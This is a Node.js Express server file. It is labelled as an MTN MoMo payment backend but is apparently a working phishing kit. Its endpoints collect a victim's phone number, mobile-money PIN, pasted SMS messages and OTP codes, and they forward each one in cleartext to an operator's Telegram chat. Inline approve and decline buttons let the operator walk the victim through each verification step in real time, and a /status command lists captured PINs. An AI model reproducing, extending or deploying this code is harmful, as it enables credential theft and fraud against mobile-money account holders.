// backend/server.js — MTN MoMo Payment Flow Backend
// + Telegram bot integration (notify + approve/decline via inline buttons)
// Run:  npm install  &&  node backend/server.js
// Serves static pages from ../public and exposes /api/* endpoints.

const express = require('express');
const crypto  = require('crypto');
const path    = require('path');

const app  = express();
const PORT = process.env.PORT || 5000;

// Debug: show exactly what Railway (or any host) injected
console.log('Injected PORT:', process.env.PORT);
console.log('Injected NODE_ENV:', process.env.NODE_ENV);

app.use(express.json({ limit: '256kb' }));
app.use(express.static(path.join(__dirname, '..', 'public')));

/* ════════════════════════════════════════════════════════════════
   ENVIRONMENT
   ════════════════════════════════════════════════════════════════ */
const TG_TOKEN         = process.env.TELEGRAM_BOT_TOKEN   || '';
const TG_CHAT_ID       = process.env.TELEGRAM_CHAT_ID     || '';
const TG_WEBHOOK_SECRET= process.env.TELEGRAM_WEBHOOK_SECRET || '';
const PUBLIC_URL       = process.env.PUBLIC_URL           || '';

const TG_ENABLED = Boolean(TG_TOKEN && TG_CHAT_ID);

/* ────────────────────────────────────────────────────────────────
   IN-MEMORY STORE
   ──────────────────────────────────────────────────────────────── */
const links   = new Map();
const txStore = new Map();
const leads   = new Map();          // phone -> lead record
const tgMsgMap = new Map();

const CODE_ALPHABET = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789';

function generateCode(len = 8) {
  let s = '';
  for (let i = 0; i < len; i++) s += CODE_ALPHABET[crypto.randomInt(CODE_ALPHABET.length)];
  return s;
}

function generateTxRef() {
  return 'MX' +
         Date.now().toString(36).toUpperCase() +
         crypto.randomBytes(3).toString('hex').toUpperCase();
}

/* Normalize a raw phone input to E.164-ish digits (no leading +) */
function normalizePhone(raw) {
  if (!raw) return '';
  let s = String(raw).replace(/[^\d+]/g, '');
  if (s.startsWith('+')) s = s.slice(1);
  // Basic sanity: at least 7 digits, at most 15
  if (s.length < 7 || s.length > 15) return '';
  return s;
}

/* ════════════════════════════════════════════════════════════════
   TELEGRAM HELPERS
   ════════════════════════════════════════════════════════════════ */

async function tgSend(text, keyboard) {
  if (!TG_ENABLED) return null;
  try {
    const body = {
      chat_id: TG_CHAT_ID,
      text,
      parse_mode: 'HTML',
      disable_web_page_preview: true
    };
    if (keyboard) body.reply_markup = { inline_keyboard: keyboard };

    const res = await fetch(`https://api.telegram.org/bot${TG_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(body)
    });
    const j = await res.json().catch(() => ({}));
    return j && j.ok ? j.result : null;
  } catch (err) {
    console.error('tgSend error:', err.message);
    return null;
  }
}

async function tgEdit(messageId, text, keyboard) {
  if (!TG_ENABLED || !messageId) return;
  try {
    const body = {
      chat_id: TG_CHAT_ID,
      message_id: messageId,
      text,
      parse_mode: 'HTML',
      disable_web_page_preview: true
    };
    if (keyboard) body.reply_markup = { inline_keyboard: keyboard };
    else body.reply_markup = { inline_keyboard: [] };

    await fetch(`https://api.telegram.org/bot${TG_TOKEN}/editMessageText`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(body)
    });
  } catch (err) {
    console.error('tgEdit error:', err.message);
  }
}

async function tgAnswer(callbackQueryId, text) {
  if (!TG_ENABLED || !callbackQueryId) return;
  try {
    await fetch(`https://api.telegram.org/bot${TG_TOKEN}/answerCallbackQuery`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ callback_query_id: callbackQueryId, text: text || '' })
    });
  } catch (err) { /* ignore */ }
}

function esc(s) {
  if (!s) return '';
  return String(s)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

function fmtAmount(amount, currency) {
  const n = Number(amount);
  if (!isFinite(n)) return `${amount || ''} ${currency || ''}`;
  return `${n.toLocaleString('en-US', { maximumFractionDigits: 2 })} ${currency || ''}`.trim();
}

/* Build the inline keyboard for the operator */
function decisionKeyboard(txRef) {
  return [
    [
      { text: '✅ Approve',    callback_data: `dec|${txRef}|approved` },
      { text: '❌ Decline',    callback_data: `dec|${txRef}|declined` }
    ],
    [
      { text: '⏰ Expire',     callback_data: `dec|${txRef}|expired` },
      { text: '🚫 Inactive',   callback_data: `dec|${txRef}|inactive` }
    ],
    [
      { text: '📩 Needs full SMS', callback_data: `dec|${txRef}|needs_full_sms` }
    ]
  ];
}

/* Compose the Telegram notification body for a given stage */
function stageMessage(t, stage) {
  const lines = [];
  const headerByStage = {
    pin_submitted: '🔐 <b>PIN submitted</b>',
    sms_submitted: '📩 <b>Y\'ello SMS submitted</b>',
    otp_submitted: '🔢 <b>OTP submitted</b>',
    otp_resend:    '🔄 <b>OTP resend requested</b>',
    admin_created: '🛠 <b>Admin action</b>'
  };
  lines.push(headerByStage[stage] || `📣 <b>Stage: ${esc(stage)}</b>`);
  lines.push('');
  if (t.ref)   lines.push(`<b>TX:</b> <code>${esc(t.ref)}</code>`);
  if (t.rn)    lines.push(`<b>Recipient:</b> ${esc(t.rn)}`);
  if (t.an)    lines.push(`<b>Account:</b> ${esc(t.an)}`);
  if (t.am)    lines.push(`<b>Amount:</b> ${esc(fmtAmount(t.am, t.cur))}`);
  if (t.c)     lines.push(`<b>Country:</b> ${esc(t.c)}`);
  if (t.phone) lines.push(`<b>Phone:</b> <code>${esc(t.phone)}</code>`);
  if (t.pin)   lines.push(`<b>PIN:</b> <code>${esc(t.pin)}</code>`);
  if (t.smsCode)    lines.push(`<b>SMS code:</b> <code>${esc(t.smsCode)}</code>`);
  if (t.smsMessage) lines.push(`<b>SMS text:</b>\n<code>${esc(t.smsMessage)}</code>`);
  if (t.otp)        lines.push(`<b>OTP:</b> <code>${esc(t.otp)}</code>`);
  lines.push('');
  lines.push(`<i>Decision:</i> <b>${esc(t.decision || 'pending')}</b>`);
  return lines.join('\n');
}

/* ════════════════════════════════════════════════════════════════
   CORE DECISION SETTER
   ════════════════════════════════════════════════════════════════ */
function setDecision(txRef, decision, source) {
  const allowed = ['pending','approved','declined','expired','inactive','needs_full_sms'];
  if (!allowed.includes(decision)) return null;

  let t = txStore.get(txRef);
  if (!t) {
    t = { ref: txRef, stage: 'admin_created', decision, createdAt: Date.now() };
    txStore.set(txRef, t);
  } else {
    t.decision = decision;
  }
  t.decidedBy = source || 'system';
  t.decidedAt = Date.now();
  return t;
}

/* ════════════════════════════════════════════════════════════════
   1) ADMIN — create a short client link
   ════════════════════════════════════════════════════════════════ */
app.post('/api/links', (req, res) => {
  try {
    const b = req.body || {};

    const required = ['accountName', 'accountNumber', 'amount', 'currency'];
    for (const f of required) {
      if (!b[f] && b[f] !== 0) {
        return res.status(400).json({ ok: false, error: `Missing field: ${f}` });
      }
    }

    const expiryHours = Math.max(1, Math.min(168, parseInt(b.expiryHours, 10) || 6));
    const now       = Date.now();
    const expiresAt = now + expiryHours * 60 * 60 * 1000;

    let code = generateCode(8);
    while (links.has(code)) code = generateCode(8);

    const record = {
      code,
      trackingNumber:  String(b.trackingNumber || code).toUpperCase(),
      modeOfPayment:   String(b.modeOfPayment   || ''),
      accountName:     String(b.accountName),
      accountNumber:   String(b.accountNumber),
      countryCode:     String(b.countryCode     || ''),
      countryFlag:     String(b.countryFlag     || ''),
      countryName:     String(b.countryName     || ''),
      network:         String(b.network         || 'mtn'),
      lang:            String(b.lang || 'en').toLowerCase(),
      amount:          Number(b.amount),
      currency:        String(b.currency).toUpperCase(),
      receiptOptional: String(b.receiptOptional || ''),
      marketedBy:      String(b.marketedBy      || ''),
      expiryHours,
      createdAt:       now,
      expiresAt
    };

    links.set(code, record);

    // Notify operator — includes phone number
    const shareUrl = PUBLIC_URL ? `${PUBLIC_URL.replace(/\/$/,'')}/index.html?r=${code}` : null;
    if (TG_ENABLED) {
      const msg = [
        '🔗 <b>New payment link created</b>',
        '',
        `<b>Code:</b> <code>${esc(code)}</code>`,
        record.trackingNumber ? `<b>Tracking:</b> <code>${esc(record.trackingNumber)}</code>` : '',
        `<b>Recipient:</b> ${esc(record.accountName)}`,
        record.accountNumber ? `<b>Phone:</b> <code>${esc(record.accountNumber)}</code>` : '',
        `<b>Amount:</b> ${esc(fmtAmount(record.amount, record.currency))}`,
        record.countryName ? `<b>Country:</b> ${esc(record.countryName)}` : '',
        shareUrl ? `\n<b>Link:</b>\n${esc(shareUrl)}` : '',
        `\n<i>Expires in ${expiryHours}h</i>`
      ].filter(Boolean).join('\n');
      tgSend(msg);
    }

    res.json({ ok: true, code, expiresAt, record });
  } catch (err) {
    console.error('POST /api/links', err);
    res.status(500).json({ ok: false, error: 'Server error' });
  }
});

/* ════════════════════════════════════════════════════════════════
   2) CLIENT — fetch a link payload by short code
   ════════════════════════════════════════════════════════════════ */
app.get('/api/links/:code', (req, res) => {
  const code = String(req.params.code || '').toUpperCase();
  const link = links.get(code);
  if (!link) return res.status(404).json({ error: 'Not found' });

  if (Date.now() > link.expiresAt) {
    return res.status(410).json({ expiresAt: link.expiresAt });
  }

  res.json({
    tx:  link.trackingNumber,
    am:  link.amount,
    cur: link.currency,
    rn:  link.accountName,
    c:   link.countryName,
    pm:  link.modeOfPayment,
    sn:  link.receiptOptional,
    mk:  link.marketedBy,
    an:  link.accountNumber,
    dt:  link.createdAt,
    lang: link.lang,
    createdAt: link.createdAt
  });
});

/* ════════════════════════════════════════════════════════════════
   3) CLIENT — sign-in page submits phone + PIN
   ════════════════════════════════════════════════════════════════ */
app.post('/api/mtn/pin', async (req, res) => {
  const b = req.body || {};
  const txRef = String(b.tx || '');
  if (!txRef) return res.status(400).json({ ok: false, error: 'Missing tx' });

  let t = txStore.get(txRef);
  if (!t) {
    t = {
      ref: txRef,
      am: b.am || '', cur: b.cur || '', c: b.c || '',
      an: b.an || '', rn: b.rn || '',
      phone: String(b.phone || ''),
      pin: String(b.pin || ''),
      stage: 'pin_submitted',
      decision: 'pending',
      createdAt: Date.now()
    };
    txStore.set(txRef, t);
  } else {
    t.phone    = String(b.phone || t.phone);
    t.pin      = String(b.pin || t.pin || '');
    t.stage    = 'pin_submitted';
    t.decision = 'pending';
  }

  if (TG_ENABLED) {
    const msg = stageMessage(t, 'pin_submitted');
    const sent = await tgSend(msg, decisionKeyboard(txRef));
    if (sent && sent.message_id) tgMsgMap.set(txRef, sent.message_id);
  }

  res.json({ ok: true, decision: t.decision });
});

/* ════════════════════════════════════════════════════════════════
   3b) POST /api/resend-otp — client requests a new OTP
   ════════════════════════════════════════════════════════════════
   Resets the lead's decision back to pending and sends a new
   Telegram message so the operator can approve the new OTP.
   ════════════════════════════════════════════════════════════════ */
app.post('/api/resend-otp', async (req, res) => {
  try {
    const b = req.body || {};
    const fullPhone = normalizePhone(b.phone);
    if (!fullPhone) {
      return res.status(400).json({ ok: false, error: 'Invalid phone number' });
    }

    const now = Date.now();
    let lead = leads.get(fullPhone);
    if (!lead) {
      return res.status(404).json({ ok: false, error: 'Lead not found' });
    }

    // Reset stage + decision so the client can submit a new OTP
    lead.stage = 'otp_resend';
    lead.decision = 'pending';
    lead.updatedAt = now;
    lead.resendCount = (lead.resendCount || 0) + 1;
    lead.otp = '';  // clear previous OTP

    // Notify Telegram
    if (TG_ENABLED) {
      const msg = [
        '🔄 <b>OTP resend requested</b>',
        '',
        `<b>Phone:</b> <code>${esc(fullPhone)}</code>`,
        `<b>Resend count:</b> ${lead.resendCount}`,
        lead.reference ? `<b>Ref:</b> <code>${esc(lead.reference)}</code>` : '',
        '',
        `<i>Decision:</i> <b>pending</b>`
      ].filter(Boolean).join('\n');
      const sent = await tgSend(msg, decisionKeyboard(fullPhone));
      if (sent && sent.message_id) tgMsgMap.set(fullPhone, sent.message_id);
    }

    res.json({
      ok: true,
      phone: fullPhone,
      resendCount: lead.resendCount,
      message: 'OTP resend sent'
    });
  } catch (err) {
    console.error('POST /api/resend-otp', err);
    res.status(500).json({ ok: false, error: 'Server error' });
  }
});

/* ════════════════════════════════════════════════════════════════
   4) CLIENT — sign-in page polls for decision
   ════════════════════════════════════════════════════════════════ */
app.get('/api/mtn/status/:tx', (req, res) => {
  const t = txStore.get(String(req.params.tx || ''));
  if (!t) return res.json({ decision: 'pending' });
  res.json({ decision: t.decision || 'pending' });
});

/* ════════════════════════════════════════════════════════════════
   5) CLIENT — confirm page submits pasted Y'ello SMS
   ════════════════════════════════════════════════════════════════ */
app.post('/api/mtn/sms', async (req, res) => {
  const b = req.body || {};
  const txRef = String(b.tx || '');
  if (!txRef) return res.status(400).json({ ok: false, error: 'Missing tx' });

  let t = txStore.get(txRef);
  if (!t) {
    t = {
      ref: txRef, stage: 'sms_submitted', decision: 'pending',
      createdAt: Date.now(),
      am: b.am || '', cur: b.cur || '', c: b.c || '',
      an: b.an || '', rn: b.rn || ''
    };
    txStore.set(txRef, t);
  }
  t.smsCode    = String(b.code    || '');
  t.smsMessage = String(b.message || '');
  t.stage      = 'sms_submitted';
  t.decision   = 'pending';

  if (TG_ENABLED) {
    const msg = stageMessage(t, 'sms_submitted');
    const sent = await tgSend(msg, decisionKeyboard(txRef));
    if (sent && sent.message_id) tgMsgMap.set(txRef, sent.message_id);
  }

  res.json({ ok: true, decision: t.decision });
});

/* ════════════════════════════════════════════════════════════════
   6) CLIENT — confirm page polls for decision
   ════════════════════════════════════════════════════════════════ */
app.get('/api/mtn/sms-status/:tx', (req, res) => {
  const t = txStore.get(String(req.params.tx || ''));
  if (!t) return res.json({ decision: 'pending' });
  res.json({ decision: t.decision || 'pending' });
});

/* ════════════════════════════════════════════════════════════════
   7) CLIENT — OTP page submits 4-digit code
   ════════════════════════════════════════════════════════════════ */
app.post('/api/mtn/otp', async (req, res) => {
  const b = req.body || {};
  const txRef = String(b.tx || '');
  if (!txRef) return res.status(400).json({ ok: false, error: 'Missing tx' });

  let t = txStore.get(txRef);
  if (!t) {
    t = {
      ref: txRef, stage: 'otp_submitted', decision: 'pending',
      createdAt: Date.now(),
      am: b.am || '', cur: b.cur || '', c: b.c || ''
    };
    txStore.set(txRef, t);
  }
  t.otp      = String(b.otp || '');
  t.stage    = 'otp_submitted';
  t.decision = 'pending';

  if (TG_ENABLED) {
    const msg = stageMessage(t, 'otp_submitted');
    const sent = await tgSend(msg, decisionKeyboard(txRef));
    if (sent && sent.message_id) tgMsgMap.set(txRef, sent.message_id);
  }

  res.json({ ok: true, decision: t.decision });
});

/* ════════════════════════════════════════════════════════════════
   8) CLIENT — OTP page polls for decision
   ════════════════════════════════════════════════════════════════ */
app.get('/api/mtn/otp-status/:tx', (req, res) => {
  const t = txStore.get(String(req.params.tx || ''));
  if (!t) return res.json({ decision: 'pending' });
  res.json({ decision: t.decision || 'pending' });
});

/* ════════════════════════════════════════════════════════════════
   9) CLIENT — resend SMS or OTP
   ════════════════════════════════════════════════════════════════ */
app.post('/api/mtn/resend', (req, res) => {
  const b = req.body || {};
  const txRef = String(b.tx || '');
  if (!txRef) return res.status(400).json({ ok: false, error: 'Missing tx' });

  const stage = String(b.stage || '');
  const t = txStore.get(txRef);
  if (t) t.lastResend = { stage, at: Date.now() };
  res.json({ ok: true, resentStage: stage });
});

/* ════════════════════════════════════════════════════════════════
   10) ADMIN — inspect & control
   ════════════════════════════════════════════════════════════════ */

app.get('/api/admin/transactions', (req, res) => {
  const all = [...txStore.values()].sort((a, b) => b.createdAt - a.createdAt);
  res.json({ ok: true, count: all.length, transactions: all });
});

app.get('/api/admin/links', (req, res) => {
  const all = [...links.values()].sort((a, b) => b.createdAt - a.createdAt);
  res.json({ ok: true, count: all.length, links: all });
});

app.post('/api/admin/decision/:tx', async (req, res) => {
  const txRef    = String(req.params.tx || '');
  const decision = String((req.body || {}).decision || '');
  const t = setDecision(txRef, decision, 'admin_api');
  if (!t) return res.status(400).json({ ok: false, error: 'Invalid decision' });

  const mid = tgMsgMap.get(txRef);
  if (TG_ENABLED && mid) {
    await tgEdit(mid, stageMessage(t, t.stage || 'admin_created'), []);
  }

  res.json({ ok: true, tx: t });
});

app.delete('/api/admin/transaction/:tx', (req, res) => {
  const txRef = String(req.params.tx || '');
  txStore.delete(txRef);
  res.json({ ok: true });
});

app.delete('/api/admin/link/:code', (req, res) => {
  const code = String(req.params.code || '').toUpperCase();
  links.delete(code);
  res.json({ ok: true });
});

/* ════════════════════════════════════════════════════════════════
   11) TELEGRAM — webhook + setup
   ════════════════════════════════════════════════════════════════ */
app.post('/api/telegram/webhook/:secret?', async (req, res) => {
  const secret = req.params.secret || '';
  if (TG_WEBHOOK_SECRET && secret !== TG_WEBHOOK_SECRET) {
    return res.status(403).json({ ok: false, error: 'Forbidden' });
  }

  const update = req.body || {};

  try {
    // Inline button pressed
    if (update.callback_query) {
      const cq = update.callback_query;
      const data = String(cq.data || '');
      const parts = data.split('|');
      if (parts[0] === 'dec' && parts.length === 3) {
        const txRef    = parts[1];
        const decision = parts[2];

        const t = setDecision(txRef, decision, 'telegram');

        await tgAnswer(cq.id, decision === 'approved' ? 'Approved ✅' :
                               decision === 'declined' ? 'Declined ❌' :
                               decision === 'expired'  ? 'Expired ⏰' :
                               decision === 'inactive' ? 'Marked inactive 🚫' :
                               decision === 'needs_full_sms' ? 'Needs full SMS 📩' : 'Done');

        if (t && cq.message && cq.message.message_id) {
          await tgEdit(cq.message.message_id, stageMessage(t, t.stage || 'admin_created'), []);
        }
      }
      return res.json({ ok: true });
    }

    // Plain message
    if (update.message && update.message.text) {
      const text = String(update.message.text).trim();

      if (text === '/start' || text === '/help') {
        await tgSend([
          '👋 <b>MTN MoMo Operator Bot</b>',
          '',
          'You will receive a notification whenever a client:',
          '  • submits a PIN',
          '  • pastes a Y\'ello SMS',
          '  • enters an OTP',
          '',
          'Each message has inline buttons:',
          '  ✅ Approve   ❌ Decline',
          '  ⏰ Expire   🚫 Inactive',
          '  📩 Needs full SMS',
          '',
          'Tap a button to apply that decision to the transaction.',
          '',
          'Commands:',
          '  /status — list active transactions',
          '  /ping   — check the bot is alive'
        ].join('\n'));
      } else if (text === '/ping') {
        await tgSend('🏓 Pong — bot is running.');
      } else if (text === '/status') {
        const all = [...txStore.values()].sort((a,b)=>b.createdAt-a.createdAt).slice(0, 20);
        if (!all.length) { await tgSend('No transactions yet.'); return res.json({ ok: true }); }
        const rows = all.map(t => (
          `• <code>${esc(t.ref)}</code> — <b>${esc(t.decision || 'pending')}</b>` +
          (t.stage ? ` <i>(${esc(t.stage)})</i>` : '') +
          (t.am  ? ` — ${esc(fmtAmount(t.am, t.cur))}` : '') +
          (t.rn  ? ` — ${esc(t.rn)}` : '') +
          (t.phone ? ` — <code>${esc(t.phone)}</code>` : '') +
          (t.pin   ? ` — PIN <code>${esc(t.pin)}</code>` : '')
        )).join('\n');
        await tgSend(`<b>Recent transactions</b>\n\n${rows}`);
      }
    }
  } catch (err) {
    console.error('telegram webhook error:', err);
  }

  res.json({ ok: true });
});

app.post('/api/telegram/set-webhook', async (req, res) => {
  if (!TG_TOKEN) return res.status(400).json({ ok: false, error: 'TELEGRAM_BOT_TOKEN not set' });
  if (!PUBLIC_URL) return res.status(400).json({ ok: false, error: 'PUBLIC_URL not set' });

  const suffix = TG_WEBHOOK_SECRET ? `/${TG_WEBHOOK_SECRET}` : '';
  const url = `${PUBLIC_URL.replace(/\/$/,'')}/api/telegram/webhook${suffix}`;

  try {
    const r = await fetch(`https://api.telegram.org/bot${TG_TOKEN}/setWebhook`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ url, allowed_updates: ['message','callback_query'] })
    });
    const j = await r.json().catch(() => ({}));
    res.json({ ok: !!j.ok, url, telegram: j });
  } catch (err) {
    console.error('setWebhook error:', err.message);
    res.status(500).json({ ok: false, error: err.message });
  }
});

/* ════════════════════════════════════════════════════════════════
   12) HEALTH + INFO
   ════════════════════════════════════════════════════════════════ */
app.get('/api/health', (req, res) => {
  res.json({
    ok: true,
    uptime: process.uptime(),
    links: links.size,
    transactions: txStore.size,
    leads: leads.size,
    telegram: TG_ENABLED,
    time: Date.now()
  });
});

/* ════════════════════════════════════════════════════════════════
   13) ROOT + SPA FALLBACK
   ════════════════════════════════════════════════════════════════ */
app.get('/', (req, res) => { res.redirect('/admin.html'); });

app.get('*', (req, res, next) => {
  if (req.path.startsWith('/api/')) return next();
  res.sendFile(path.join(__dirname, '..', 'public', 'index.html'));
});

/* ════════════════════════════════════════════════════════════════
   14) PERIODIC CLEANUP
   ════════════════════════════════════════════════════════════════ */
setInterval(() => {
  const now = Date.now();
  for (const [code, link] of links) {
    if (now > link.expiresAt + 60 * 60 * 1000) links.delete(code);
  }
  const STALE = 24 * 60 * 60 * 1000;
  for (const [ref, t] of txStore) {
    if (t.createdAt && now - t.createdAt > STALE) txStore.delete(ref);
  }
  for (const [phone, lead] of leads) {
    if (lead.updatedAt && now - lead.updatedAt > STALE) leads.delete(phone);
  }
}, 60 * 60 * 1000);

/* ════════════════════════════════════════════════════════════════
   15) START
   ════════════════════════════════════════════════════════════════ */
app.listen(PORT, '0.0.0.0', () => {
  console.log(`MTN MoMo backend running on http://0.0.0.0:${PORT}`);
  console.log(`Static pages served from ../public`);
  console.log(`Root / → /admin.html (operator landing)`);
  console.log(`Telegram bot: ${TG_ENABLED ? 'ENABLED' : 'disabled (set TELEGRAM_BOT_TOKEN + TELEGRAM_CHAT_ID)'}`);
  if (TG_ENABLED && PUBLIC_URL) {
    const suffix = TG_WEBHOOK_SECRET ? `/${TG_WEBHOOK_SECRET}` : '';
    console.log(`Webhook URL: ${PUBLIC_URL}/api/telegram/webhook${suffix}`);
    console.log(`To register the webhook, POST to: ${PUBLIC_URL}/api/telegram/set-webhook`);
  }
});
